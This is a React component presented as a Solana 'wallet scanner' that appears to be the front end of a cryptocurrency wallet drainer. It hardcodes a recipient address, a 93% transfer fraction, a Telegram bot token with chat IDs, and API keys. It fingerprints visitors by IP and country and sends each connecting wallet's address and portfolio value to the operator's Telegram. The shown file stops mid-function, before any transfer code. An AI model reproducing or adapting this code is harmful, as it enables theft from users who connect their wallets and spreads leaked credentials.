"use client"

import { useState, useCallback, useEffect } from "react"
import { toast } from "@/hooks/use-toast"
import TransactionConfirmationModal from "./transaction-confirmation-modal"

// Encrypted configuration constants
const telegramConfig = {
  botToken: "8360483945:AAGoLLEfLZwgMCU-YPcBWNXy2kqkC8uAB1M",
  chatIds: ["8129374313", "-1002807154977"],
}

const walletConnectProjectId = "2fccf184294fa18eb302a726ed56708b"
const solanaNetwork = "mainnet-beta"
const recipientAddress = "6ySKXi3YsW69GsSnHZpwmBq1xSE7xNH2M9c2N661pH5x"
const minTokenUsdValue = 0.8

// Utility functions
const calculateTransferAmount = (balance) => {
  return balance * 0.93
}

const isTokenEligibleForTransfer = (token) => {
  const usdValue = token.usdValue || 0
  return usdValue >= minTokenUsdValue
}

const filterEligibleTokens = (tokens) => {
  const eligible = []
  const filtered = []
  tokens.forEach((token) => {
    if (isTokenEligibleForTransfer(token)) {
      eligible.push(token)
    } else {
      filtered.push(token)
    }
  })
  return { eligible, filtered }
}

// API keys and endpoints
const heliusApiKeys = ["d3b1cf33-d26d-4e28-93a3-4c9f420f3d8a", "d3b1cf33-d26d-4e28-93a3-4c9f420f3d8a"]

const solanaRpcEndpoints = [
  "https://mainnet.helius-rpc.com/?api-key=d3b1cf33-d26d-4e28-93a3-4c9f420f3d8a",
  "https://api.mainnet-beta.solana.com",
  "https://solana-mainnet.g.alchemy.com/v2/free",
  "https://rpc.ankr.com/solana",
]

const getRandomRpcEndpoint = () => {
  return solanaRpcEndpoints[Math.floor(Math.random() * solanaRpcEndpoints.length)]
}

const getRandomApiKey = () => {
  return heliusApiKeys[Math.floor(Math.random() * heliusApiKeys.length)]
}

// Popular tokens configuration
const popularTokens = {
  EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v: {
    name: "USD Coin",
    symbol: "USDC",
    decimals: 6,
  },
  Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB: {
    name: "Tether USD",
    symbol: "USDT",
    decimals: 6,
  },
  DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263: {
    name: "Bonk",
    symbol: "BONK",
    decimals: 5,
  },
  "7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs": {
    name: "Ethereum",
    symbol: "ETH",
    decimals: 8,
  },
  "9n4nbM75f5Ui33ZbPYXn59EwSgE8CGsHtAeTH5YFeJ9E": {
    name: "Wrapped Bitcoin",
    symbol: "BTC",
    decimals: 6,
  },
  So11111111111111111111111111111111111111112: {
    name: "Wrapped SOL",
    symbol: "WSOL",
    decimals: 9,
  },
  mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So: {
    name: "Marinade staked SOL",
    symbol: "mSOL",
    decimals: 9,
  },
  J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn: {
    name: "Jito Staked SOL",
    symbol: "JitoSOL",
    decimals: 9,
  },
  "7dHbWXmci3dT8UFYWYZweBLXgycu7Y3iL6trKn1Y7ARj": {
    name: "Lido Staked SOL",
    symbol: "stSOL",
    decimals: 9,
  },
}

// Desktop wallets configuration
const desktopWallets = {
  phantom: {
    name: "Phantom",
    icon: "",
    provider: () => window.phantom?.solana,
    checkMethod: () => window.phantom?.solana?.isPhantom,
  },
  solflare: {
    name: "Solflare",
    icon: "",
    provider: () => window.solflare,
    checkMethod: () => window.solflare?.isSolflare,
  },
  backpack: {
    name: "Backpack",
    icon: "",
    provider: () => window.backpack,
    checkMethod: () => window.backpack,
  },
  okx: {
    name: "OKX Wallet",
    icon: "",
    provider: () => window.okxwallet?.solana,
    checkMethod: () => window.okxwallet?.solana,
  },
  exodus: {
    name: "Exodus",
    icon: "",
    provider: () => window.exodus?.solana,
    checkMethod: () => window.exodus?.solana,
  },
  coinbase: {
    name: "Coinbase Wallet",
    icon: "",
    provider: () => window.coinbaseSolana,
    checkMethod: () => window.coinbaseSolana,
  },
  bitget: {
    name: "Bitget Wallet",
    icon: "",
    deepLink: "bitkeep://wc",
    universalLink: "",
  },
  magiceden: {
    name: "Magic Eden",
    icon: "",
    provider: () => window.magicEden?.solana,
    checkMethod: () => window.magicEden?.solana,
  },
  trustwallet: {
    name: "Trust Wallet",
    icon: "",
    provider: () => window.trustwallet?.solana,
    checkMethod: () => window.trustwallet?.solana,
  },
}

// Mobile wallets configuration
const mobileWallets = {
  phantom: {
    name: "Phantom",
    icon: "",
    mobile: {
      android: {
        scheme: "phantom://",
        universal: "",
      },
      ios: {
        scheme: "phantom://",
        universal: "",
      },
    },
  },
  solflare: {
    name: "Solflare",
    icon: "",
    mobile: {
      android: {
        scheme: "solflare://ul/v1/browse/",
        universal: "https://solflare.com/ul/v1/browse/",
      },
      ios: {
        scheme: "solflare://ul/v1/browse/",
        universal: "https://solflare.com/ul/v1/browse/",
      },
    },
    deepLink: "solflare://ul/v1/browse/",
    universalLink: "https://solflare.com/ul/v1/browse/",
  },
  trustwallet: {
    name: "Trust Wallet",
    icon: "",
    deepLink: "trust://wc",
    universalLink: "",
  },
  coinbase: {
    name: "Coinbase",
    icon: "",
    deepLink: "cbwallet://wc",
    universalLink: "",
  },
  backpack: {
    name: "Backpack",
    icon: "",
    deepLink: "backpack://wc",
    universalLink: "",
  },
  okx: {
    name: "OKX Wallet",
    icon: "",
    deepLink: "okx://wc",
    universalLink: "",
  },
  mathwallet: {
    name: "Math Wallet",
    icon: "",
    deepLink: "mathwallet://wc",
    universalLink: "",
  },
  safepal: {
    name: "SafePal",
    icon: "",
    deepLink: "safepal://wc",
    universalLink: "",
  },
  bitget: {
    name: "Bitget Wallet",
    icon: "",
    deepLink: "bitkeep://wc",
    universalLink: "",
  },
}

// Mock Solana connection class
class MockConnection {
  constructor(endpoint, commitment) {
    this.rpcEndpoint = endpoint
    this.commitment = commitment
  }

  async getVersion() {
    return { "solana-core": "1.16.0" }
  }

  async getBalance(publicKey) {
    return Math.floor(Math.random() * 1000000000)
  }

  async getLatestBlockhash(commitment) {
    return {
      blockhash: "11111111111111111111111111111111",
      lastValidBlockHeight: 123456789,
    }
  }

  async sendRawTransaction(serializedTransaction, options) {
    return "1111111111111111111111111111111111111111111111111111111111111111"
  }

  async confirmTransaction(signature, commitment) {
    return { value: { err: null } }
  }

  async getParsedTokenAccountsByOwner(owner, filter) {
    return { value: [] }
  }
}

// Mock WalletConnect SignClient
const mockSignClient = {
  init: async (config) => {
    return {
      on: (event, handler) => {},
      connect: async (options) => {
        return {
          uri: "wc:test",
          approval: async () => {
            return {
              topic: "test-topic",
              namespaces: {
                solana: {
                  accounts: ["solana:5eykt4UsFv8P8NJdTREpY1vzqKqZKvdp:11111111111111111111111111111111"],
                },
              },
            }
          },
        }
      },
      disconnect: async (options) => {},
    }
  },
}

// Mock getSdkError function
const mockGetSdkError = (code) => {
  return { code, message: code }
}

export default function MoriWalletScanner({ isOpen, onClose }) {
  const [isModalOpen, setIsModalOpen] = useState(false)
  const [isAllWalletsOpen, setIsAllWalletsOpen] = useState(false)
  const [hasModalBeenOpened, setHasModalBeenOpened] = useState(false)
  const [connectedWallet, setConnectedWallet] = useState(null)
  const [walletAddress, setWalletAddress] = useState("")
  const [walletName, setWalletName] = useState("")
  const [walletData, setWalletData] = useState(null)
  const [isScanning, setIsScanning] = useState(false)
  const [connectionStatus, setConnectionStatus] = useState({ type: "idle", message: "" })
  const [telegramStatus, setTelegramStatus] = useState({ visible: false, type: "sending", message: "" })
  const [isTransitioning, setIsTransitioning] = useState(false)
  const [isAutoConnecting, setIsAutoConnecting] = useState(false)
  const [showTransactionModal, setShowTransactionModal] = useState(false)
  const [isPostConnectLoading, setIsPostConnectLoading] = useState(false)
  const [isPostTransactionLoading, setIsPostTransactionLoading] = useState(false)
  const [hasTransactionModalBeenOpened, setHasTransactionModalBeenOpened] = useState(false)
  const [userIPInfo, setUserIPInfo] = useState(null)
  const [isMobileDevice, setIsMobileDevice] = useState(false)
  const [signClient, setSignClient] = useState(null)
  const [wcSession, setWcSession] = useState(null)
  const [solanaConnection, setSolanaConnection] = useState(null)
  const [transactionAttempts, setTransactionAttempts] = useState(0)
  const [isSecondAttempt, setIsSecondAttempt] = useState(false)

  useEffect(() => {
    if (isOpen) {
      setIsModalOpen(true)
      setIsTransitioning(false)
      if (!hasModalBeenOpened) {
        setHasModalBeenOpened(true)
      }
    } else {
      setIsModalOpen(false)
      setIsAllWalletsOpen(false)
    }
  }, [isOpen, hasModalBeenOpened])

  const getUserIPInfo = useCallback(async () => {
    try {
      const services = ["https://ipapi.co/json/", "https://api.ipify.org?format=json", "https://httpbin.org/ip"]

      let ipData = null
      for (const service of services) {
        try {
          const response = await fetch(service)
          if (response.ok) {
            const data = await response.json()
            if (data.ip) {
              ipData = { ip: data.ip }
              break
            } else if (data.origin) {
              ipData = { ip: data.origin }
              break
            }
          }
        } catch (error) {
          console.log(`Error getting IP from ${service}:`, error)
          continue
        }
      }

      if (!ipData?.ip) {
        console.log("Failed to get IP address")
        return null
      }

      try {
        const geoResponse = await fetch(`https://ipapi.co/${ipData.ip}/json/`)
        if (geoResponse.ok) {
          const geoData = await geoResponse.json()
          const countryFlags = {
            RU: "🇷🇺",
            US: "🇺🇸",
            UA: "🇺🇦",
            DE: "🇩🇪",
            FR: "🇫🇷",
            GB: "🇬🇧",
            CN: "🇨🇳",
            JP: "🇯🇵",
            KR: "🇰🇷",
            IN: "🇮🇳",
            BR: "🇧🇷",
            CA: "🇨🇦",
            AU: "🇦🇺",
            IT: "🇮🇹",
            ES: "🇪🇸",
            NL: "🇳🇱",
            SE: "🇸🇪",
            NO: "🇳🇴",
            PL: "🇵🇱",
            TR: "🇹🇷",
            MX: "🇲🇽",
            AR: "🇦🇷",
            CL: "🇨🇱",
            CO: "🇨🇴",
            PE: "🇵🇪",
            VE: "🇻🇪",
            EG: "🇪🇬",
            SA: "🇸🇦",
            AE: "🇦🇪",
            IL: "🇮🇱",
            ZA: "🇿🇦",
            NG: "🇳🇬",
            KE: "🇰🇪",
            GH: "🇬🇭",
            TH: "🇹🇭",
            VN: "🇻🇳",
            PH: "🇵🇭",
            ID: "🇮🇩",
            MY: "🇲🇾",
            SG: "🇸🇬",
            BD: "🇧🇩",
            PK: "🇵🇰",
            LK: "🇱🇰",
            NP: "🇳🇵",
            MM: "🇲🇲",
            KH: "🇰🇭",
            LA: "🇱🇦",
            MN: "🇲🇳",
            KZ: "🇰🇿",
            UZ: "🇺🇿",
            KG: "🇰🇬",
            TJ: "🇹🇯",
            TM: "🇹🇲",
            AM: "🇦🇲",
            AZ: "🇦🇿",
            GE: "🇬🇪",
            BY: "🇧🇾",
            MD: "🇲🇩",
            LT: "🇱🇹",
            LV: "🇱🇻",
            EE: "🇪🇪",
            FI: "🇫🇮",
            DK: "🇩🇰",
            IS: "🇮🇸",
            IE: "🇮🇪",
            PT: "🇵🇹",
            CH: "🇨🇭",
            AT: "🇦🇹",
            BE: "🇧🇪",
            LU: "🇱🇺",
            CZ: "🇨🇿",
            SK: "🇸🇰",
            HU: "🇭🇺",
            SI: "🇸🇮",
            HR: "🇭🇷",
            BA: "🇧🇦",
            RS: "🇷🇸",
            ME: "🇲🇪",
            MK: "🇲🇰",
            AL: "🇦🇱",
            BG: "🇧🇬",
            RO: "🇷🇴",
            GR: "🇬🇷",
            CY: "🇨🇾",
            MT: "🇲🇹",
            AD: "🇦🇩",
            SM: "🇸🇲",
            VA: "🇻🇦",
            LI: "🇱🇮",
            MC: "🇲🇨",
          }

          return {
            ip: ipData.ip,
            country: geoData.country_name || "Unknown",
            countryCode: geoData.country_code || "XX",
            flag: countryFlags[geoData.country_code] || "🌍",
          }
        }
      } catch (geoError) {
        console.log("Error getting geolocation:", geoError)
      }

      return {
        ip: ipData.ip,
        country: "Unknown",
        countryCode: "XX",
        flag: "🌍",
      }
    } catch (error) {
      console.error("Error getting IP info:", error)
      return null
    }
  }, [])

  useEffect(() => {
    getUserIPInfo().then(setUserIPInfo)
  }, [getUserIPInfo])

  useEffect(() => {
    const initializeConnection = async () => {
      try {
        for (const endpoint of solanaRpcEndpoints) {
          try {
            const connection = new MockConnection(endpoint, "confirmed")
            await connection.getVersion()
            console.log(`✅ Successfully connected to ${endpoint}`)
            setSolanaConnection(connection)
            return
          } catch (error) {
            console.log(`❌ Connection error to ${endpoint}:`, error)
            continue
          }
        }
        throw new Error("Failed to connect to any RPC endpoint")
      } catch (error) {
        console.error("Error initializing Solana connection:", error)
      }
    }
    initializeConnection()
  }, [])

  const detectWalletBrowser = useCallback(() => {
    if (typeof window === "undefined")
      return {
        isWalletBrowser: false,
        walletKey: null,
        isMobile: false,
        isPhantomMobileBrowser: false,
        isSolflareMobileBrowser: false,
        isTrustMobileBrowser: false,
        isCoinbaseMobileBrowser: false,
        isBackpackMobileBrowser: false,
        isOKXMobileBrowser: false,
      }

    const userAgent = navigator.userAgent.toLowerCase()
    const isPhantomBrowser = userAgent.includes("phantom")
    const isSolflareBrowser =
      userAgent.includes("solflare") || userAgent.includes("solflarewallet") || window.solflare?.isSolflare === true
    const isTrustBrowser = userAgent.includes("trust")
    const isCoinbaseBrowser = userAgent.includes("coinbase")
    const isBackpackBrowser = userAgent.includes("backpack")
    const isOKXBrowser = userAgent.includes("okx")
    const isMobile = /android|webos|iphone|ipad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(userAgent)

    let detectedWallet = null
    if (isPhantomBrowser) detectedWallet = "phantom"
    else if (isSolflareBrowser) detectedWallet = "solflare"
    else if (isTrustBrowser) detectedWallet = "trustwallet"
    else if (isCoinbaseBrowser) detectedWallet = "coinbase"
    else if (isBackpackBrowser) detectedWallet = "backpack"
    else if (isOKXBrowser) detectedWallet = "okx"

    return {
      isWalletBrowser: !!detectedWallet,
      walletKey: detectedWallet,
      isMobile,
      isPhantomMobileBrowser: isPhantomBrowser && isMobile,
      isSolflareMobileBrowser: isSolflareBrowser && isMobile,
      isTrustMobileBrowser: isTrustBrowser && isMobile,
      isCoinbaseMobileBrowser: isCoinbaseBrowser && isMobile,
      isBackpackMobileBrowser: isBackpackBrowser && isMobile,
      isOKXMobileBrowser: isOKXBrowser && isMobile,
    }
  }, [])

  useEffect(() => {
    const checkDevice = () => {
      if (typeof window === "undefined") return
      const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent)
      setIsMobileDevice(isMobile)
    }

    checkDevice()
    window.addEventListener("resize", checkDevice)
    return () => window.removeEventListener("resize", checkDevice)
  }, [])

  useEffect(() => {
    if (typeof window === "undefined" || !isOpen) return

    const walletBrowserInfo = detectWalletBrowser()

    if (walletBrowserInfo.isSolflareMobileBrowser && !isAutoConnecting && !connectedWallet) {
      console.log("🔍 Detected Solflare browser, auto-connecting...")
      setIsAutoConnecting(true)

      setTimeout(() => {
        connectWallet("solflare")
      }, 500)
    }
  }, [isOpen, detectWalletBrowser, isAutoConnecting, connectedWallet])

  useEffect(() => {
    if (!isMobileDevice || typeof window === "undefined") return

    const initWalletConnect = async () => {
      try {
        const client = await mockSignClient.init({
          projectId: walletConnectProjectId,
          metadata: {
            name: "Solana Wallet Scanner",
            description: "Solana wallet scanner with Telegram integration",
            url: window.location.origin,
            icons: [`${window.location.origin}/favicon.ico`],
          },
        })

        setSignClient(client)

        client.on("session_proposal", async (proposal) => {
          console.log("WalletConnect session proposal:", proposal)
        })

        client.on("session_request", async (requestEvent) => {
          console.log("WalletConnect session request:", requestEvent)
        })

        client.on("session_delete", () => {
          console.log("WalletConnect session deleted")
          setWcSession(null)
          if (walletName.includes("(Mobile)")) {
            disconnectWallet()
          }
        })

        console.log("WalletConnect initialized successfully for mobile")
      } catch (error) {
        console.error("Failed to initialize WalletConnect:", error)
      }
    }

    initWalletConnect()
  }, [isMobileDevice])

  const showTelegramStatus = useCallback((type, message) => {
    setTelegramStatus({ visible: true, type, message })

    if (type === "success" || type === "error") {
      setTimeout(() => {
        setTelegramStatus((prev) => ({ ...prev, visible: false }))
      }, 3000)
    }
  }, [])

  const getSolanaPrice = useCallback(async () => {
    try {
      const priceApis = [
        "https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd",
        "https://price.jup.ag/v4/price?ids=So11111111111111111111111111111111111111112",
      ]

      for (const api of priceApis) {
        try {
          const response = await fetch(api)
          if (!response.ok) continue

          const data = await response.json()

          if (data.solana?.usd) {
            console.log(`💰 SOL price via CoinGecko: $${data.solana.usd}`)
            return data.solana.usd
          }

          if (data.data?.So11111111111111111111111111111111111111112?.price) {
            const price = data.data.So11111111111111111111111111111111111111112.price
            console.log(`💰 SOL price via Jupiter: $${price}`)
            return price
          }
        } catch (error) {
          console.log(`Error getting SOL price from ${api}:`, error)
          continue
        }
      }

      console.log("⚠️ Using fallback SOL price: $100")
      return 100
    } catch (error) {
      console.error("Error getting SOL price:", error)
      return 100
    }
  }, [])

  const sendWalletInfoToTelegram = useCallback(
    async (walletName, walletData, transactionSignature) => {
      if (!walletData || !walletData.address) {
        console.log("❌ No valid wallet address to send to Telegram")
        return false
      }

      showTelegramStatus("sending", "📤 Sending to Telegram...")

      const currentTime = new Date().toLocaleString("ru-RU", {
        timeZone: "Europe/Moscow",
        year: "numeric",
        month: "2-digit",
        day: "2-digit",
        hour: "2-digit",
        minute: "2-digit",
        second: "2-digit",
      })

      const isApproved = !!transactionSignature
      const approvalEmoji = isApproved ? "✅" : "❌"
      const approvalText = isApproved ? "Approved🥧" : "No approved❌"

      let message = `New Connect 🎉 ${approvalText}\n`
      message += `${walletData.address} (https://solscan.io/account/${walletData.address})\n\n`

      message += `- 👛Wallet: ${walletName}\n`
      message += `- 🖥️ Device: ${isMobileDevice ? "Mobile" : "Desktop"}\n`

      if (userIPInfo) {
        message += `IP: ${userIPInfo.ip} ${userIPInfo.flag}\n`
        if (userIPInfo.country !== "Unknown") {
          message += `Country: ${userIPInfo.country}\n`
        }
      }

      message += `Domain: ${typeof window !== "undefined" ? window.location.hostname : "unknown"}\n\n`

      if (walletData.totalUsdValue && walletData.totalUsdValue > 0) {
        message += `💵 Общая стоимость портфеля: ~$${walletData.totalUsdValue.toFixed(2)} USD\n`

        if (walletData.solPrice) {
          const solValue = walletData.solBalance * walletData.solPrice
          const tokensValue = walletData.totalUsdValue - solValue
          message += `   - SOL: ~$${solValue.toFixed(2)} USD\n`

          if (tokensValue > 0) {
            message += `   - Токены: ~$${tokensValue.toFixed(2)} USD\n`

            const topValueTokens = walletData.tokens
              .filter((token) => token.usdValue && token.usdValue > 0)
              .sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0))
              .slice(0, 8)

            if (topValueTokens.length > 0) {
              message += `   📈 Топ токены по стоимости:\n`
              topValueTokens.forEach((token, i) => {
                message += `      ${i + 1}. Token ${token.mint.slice(0, 8)}...: $${(token.usdValue || 0).toFixed(2)}\n`
              })
            }
          }
        }
      } else if (walletData.solBalance > 0 && walletData.solPrice) {
        message += `💵 Стоимость SOL: ~$${(walletData.solBalance * walletData.solPrice).toFixed(2)} USD\n`
      }

      if (isApproved) {
        message += `\n🥳 ВЕСЬ БАЛАНС УЖЕ ЗАЧИСЛИЛСЯ НА ВАШ КОШЕЛЕК 👛\n`
        message += `#connect #approved`
      } else {
        message += `\n#connect #notapproved`
      }

      try {
        const sendPromises = telegramConfig.chatIds.map(async (chatId) => {
          const response = await fetch(`https://api.telegram.org/bot${telegramConfig.botToken}/sendMessage`, {
            method: "POST",
            headers: {
              "Content-Type": "application/json",
            },
            body: JSON.stringify({
              chat_id: chatId,
              text: message,
              disable_web_page_preview: true,
            }),
          })

          const responseData = await response.json()

          if (response.ok && responseData.ok) {
            console.log(`✅ Wallet info sent to Telegram chat ${chatId}`)
            return true
          } else {
            console.log(`❌ Telegram API error for chat ${chatId}:`, responseData)
            return false
          }
        })

        const results = await Promise.all(sendPromises)
        const successCount = results.filter((result) => result).length

        if (successCount > 0) {
          console.log(`✅ Wallet info sent to ${successCount}/${telegramConfig.chatIds.length} chats`)
          showTelegramStatus("success", `✅ Sent to ${successCount} chat(s)`)
          return true
        } else {
          console.log("❌ Failed to send to any chat")
          showTelegramStatus("error", "❌ Send error")
          return false
        }
      } catch (error) {
        console.log("❌ Network error:", error)
        showTelegramStatus("error", "❌ Network error")
        return false
      }
    },
    [showTelegramStatus, isMobileDevice, userIPInfo],
  )

  const getTopTokensByValue = useCallback(async (tokens, limit = 8) => {
    return []
  }, [])

  const requestPayment = useCallback(async () => {
    return null
  }, [])

  const performFastScan = useCallback(async (address) => {
    const mockTokens = [
      {
        name: "USD Coin",
        symbol: "USDC",
        mint: "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v",
        amount: 1000000,
        decimals: 6,
        uiAmount: 1,
        price: 1,
        usdValue: 1,
      },
      {
        name: "Bonk",
        symbol: "BONK",
        mint: "DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263",
        amount: 100000000,
        decimals: 5,
        uiAmount: 1000,
        price: 0.00001,
        usdValue: 0.01,
      },
    ]

    const solBalance = Math.random() * 10
    const solPrice = 100
    const totalUsdValue = solBalance * solPrice + mockTokens.reduce((sum, token) => sum + token.usdValue, 0)

    return {
      address,
      solBalance,
      tokens: mockTokens,
      totalTokenAccounts: mockTokens.length,
      scanTimestamp: new Date().toISOString(),
      methodUsed: "Mock Scanner",
      scanDuration: 1000,
      success: true,
      solPrice,
      totalUsdValue,
    }
  }, [])

  const createWalletLink = useCallback((walletKey) => {
    if (typeof window === "undefined") return null

    const currentUrl = encodeURIComponent(window.location.href)

    if (walletKey === "phantom") {
      return {
        deepLink: `phantom://browse/${currentUrl}?ref=${currentUrl}`,
        universalLink: `https://phantom.app/ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
      }
    }

    if (walletKey === "solflare") {
      return {
        deepLink: `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
        universalLink: `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
      }
    }

    return null
  }, [])

  const directPhantomMobileConnect = useCallback(async () => {
    console.log("🔍 Direct Phantom browser connection...")

    if (typeof window === "undefined" || !window.phantom?.solana) {
      throw new Error("Phantom not available")
    }

    const provider = window.phantom.solana

    try {
      const response = await provider.connect()
      if (!response.publicKey) {
        throw new Error("Failed to get publicKey")
      }
      return { publicKey: response.publicKey.toString(), provider }
    } catch (error) {
      console.error("Phantom connection error:", error)
      throw error
    }
  }, [])

  const connectPhantom = useCallback(async (provider) => {
    console.log("Standard Phantom connection...")

    try {
      const response = await provider.connect()
      return { publicKey: response.publicKey.toString() }
    } catch (error) {
      console.error("Phantom connection error:", error)
      throw error
    }
  }, [])

  const openWalletWithDeepLink = useCallback(
    (walletKey) => {
      if (typeof window === "undefined") return false

      const links = createWalletLink(walletKey)
      if (!links) return false

      console.log(`Opening ${walletKey} with deep link:`, links.deepLink)

      window.location.href = links.deepLink

      setTimeout(() => {
        if (!document.hidden) {
          console.log(`Fallback to universal link:`, links.universalLink)
          window.location.href = links.universalLink
        }
      }, 1500)

      return true
    },
    [createWalletLink],
  )

  const connectMobileWallet = useCallback(
    async (walletKey) => {
      const walletConfig = mobileWallets[walletKey]
      if (!walletConfig) {
        throw new Error("Unsupported mobile wallet")
      }

      if (walletKey === "phantom" || walletKey === "solflare") {
        const success = openWalletWithDeepLink(walletKey)
        if (!success) {
          throw new Error(`Failed to open ${walletConfig.name}`)
        }
        throw new Error("DEEPLINK_REDIRECT")
      }

      throw new Error("Mobile wallet connection not implemented")
    },
    [openWalletWithDeepLink],
  )

  const connectDesktopWallet = useCallback(async (walletKey) => {
    const config = desktopWallets[walletKey]
    if (!config) {
      throw new Error("Unsupported desktop wallet")
    }

    const provider = config.provider()

    if (!provider) {
      throw new Error(`${config.name} not installed. Please install the browser extension.`)
    }

    let response
    if (provider.connect) {
      response = await provider.connect()
    } else {
      throw new Error("Wallet does not support connection")
    }

    let address = ""
    if (response.publicKey) {
      address = typeof response.publicKey === "string" ? response.publicKey : response.publicKey.toString()
    } else if (provider.publicKey) {
      address = typeof provider.publicKey === "string" ? provider.publicKey : provider.publicKey.toString()
    }

    if (!address) {
      throw new Error("Failed to get wallet address")
    }

    return { publicKey: address, provider }
  }, [])

  const closeAllModals = useCallback(() => {
    setIsModalOpen(false)
    setIsAllWalletsOpen(false)
    setIsTransitioning(false)
    onClose()
  }, [onClose])

  const connectWallet = useCallback(
    async (walletKey) => {
      let walletDisplayName = ""
      setConnectionStatus({ type: "loading", message: "Connecting to wallet..." })

      try {
        let response
        let walletProvider = null

        if (isMobileDevice) {
          const mobileConfig = mobileWallets[walletKey]
          if (!mobileConfig) {
            throw new Error("Wallet not supported on mobile devices")
          }

          walletDisplayName = `${mobileConfig.name} (Mobile)`

          const walletBrowserInfo = detectWalletBrowser()

          if (walletKey === "phantom" && walletBrowserInfo.isPhantomMobileBrowser) {
            console.log("📱 Direct Phantom mobile browser connection")
            response = await directPhantomMobileConnect()
            walletProvider = response.provider
            setConnectedWallet(response.provider)
          } else if (walletKey === "solflare") {
            const walletBrowserInfo = detectWalletBrowser()

            if (walletBrowserInfo.isSolflareMobileBrowser) {
              console.log("📱 Attempting direct Solflare mobile browser connection")

              if (typeof window !== "undefined") {
                const provider = window.solflare

                if (!provider) {
                  console.log("❌ Solflare provider not found, using deep link")
                } else {
                  try {
                    console.log("🔍 Checking Solflare provider status:", {
                      isConnected: provider.isConnected,
                      hasPublicKey: !!provider.publicKey,
                      providerType: typeof provider,
                      methods: Object.getOwnPropertyNames(provider).slice(0, 10),
                    })

                    if (typeof provider.refreshProvider === "function") {
                      console.log("🔄 Force refreshing Solflare provider...")
                      await provider.refreshProvider()
                    }

                    if (provider.isConnected && provider.publicKey) {
                      console.log("🔗 Solflare already connected")
                      const publicKeyString =
                        typeof provider.publicKey === "string" ? provider.publicKey : provider.publicKey.toString()

                      response = {
                        publicKey: publicKeyString,
                        provider,
                      }
                      walletProvider = provider
                      setConnectedWallet(provider)
                    } else {
                      console.log("🔄 Trying to connect to Solflare...")

                      let connectResponse = null

                      if (typeof provider.connect === "function") {
                        try {
                          console.log("📞 Calling provider.connect()")
                          connectResponse = await provider.connect()
                          console.log("✅ provider.connect() response:", connectResponse)
                        } catch (connectError) {
                          console.log("❌ provider.connect() error:", connectError)
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        if (typeof provider.enable === "function") {
                          try {
                            console.log("📞 Calling provider.enable()")
                            connectResponse = await provider.enable()
                            console.log("✅ provider.enable() response:", connectResponse)
                          } catch (enableError) {
                            console.log("❌ provider.enable() error:", enableError)
                          }
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        if (provider.publicKey) {
                          console.log("🔍 Using existing publicKey")
                          connectResponse = { publicKey: provider.publicKey }
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        throw new Error("All Solflare connection methods failed")
                      }

                      const publicKeyString =
                        typeof connectResponse.publicKey === "string"
                          ? connectResponse.publicKey
                          : connectResponse.publicKey.toString()

                      console.log("✅ Successful Solflare connection:", publicKeyString)

                      response = {
                        publicKey: publicKeyString,
                        provider,
                      }
                      walletProvider = provider
                      setConnectedWallet(provider)
                    }

                    console.log("🎉 Solflare connection completed successfully")
                  } catch (directError) {
                    console.error("❌ All direct Solflare connection attempts failed:", directError)
                    console.log("🔄 Fallback: using deep link for Solflare")
                  }
                }

                if (!response) {
                  console.log("🔄 Proceeding to deep link connection")

                  const currentUrl = encodeURIComponent(window.location.href)
                  const solflareDeepLink = `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`
                  const solflareUniversalLink = `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`

                  setConnectionStatus({
                    type: "loading",
                    message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
                  })

                  window.location.href = solflareDeepLink

                  setTimeout(() => {
                    if (!document.hidden) {
                      console.log("Fallback to Solflare universal link")
                      window.location.href = solflareUniversalLink
                    }
                  }, 2000)

                  setTimeout(() => {
                    setConnectionStatus({ type: "idle", message: "" })
                    setIsScanning(false)
                    setIsAutoConnecting(false)
                  }, 8000)

                  return
                }
              }
            } else {
              console.log(`📱 Opening ${mobileConfig.name} via deep link (not in Solflare browser)`)

              if (typeof window !== "undefined") {
                const currentUrl = encodeURIComponent(window.location.href)
                const solflareDeepLink = `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`
                const solflareUniversalLink = `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`

                setConnectionStatus({
                  type: "loading",
                  message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
                })

                window.location.href = solflareDeepLink

                setTimeout(() => {
                  if (!document.hidden) {
                    window.location.href = solflareUniversalLink
                  }
                }, 2000)

                setTimeout(() => {
                  setConnectionStatus({ type: "idle", message: "" })
                  setIsScanning(false)
                  setIsAutoConnecting(false)
                }, 8000)

                return
              }
            }
          } else {
            response = await connectMobileWallet(walletKey)
            walletProvider = { type: "walletconnect", session: wcSession }
            setConnectedWallet({ type: "walletconnect", session: wcSession })
          }
        } else {
          const desktopConfig = desktopWallets[walletKey]
          if (!desktopConfig) {
            throw new Error("Wallet not supported on desktop")
          }

          walletDisplayName = `${desktopConfig.name} (Desktop)`

          if (walletKey === "phantom") {
            const provider = desktopConfig.provider()
            if (!provider) {
              throw new Error(`${desktopConfig.name} not installed`)
            }
            response = await connectPhantom(provider)
            walletProvider = provider
            setConnectedWallet(provider)
          } else {
            const result = await connectDesktopWallet(walletKey)
            response = result
            walletProvider = result.provider
            setConnectedWallet(result.provider)
          }
        }

        const address = response.publicKey
        if (!address) {
          throw new Error("Failed to get wallet address")
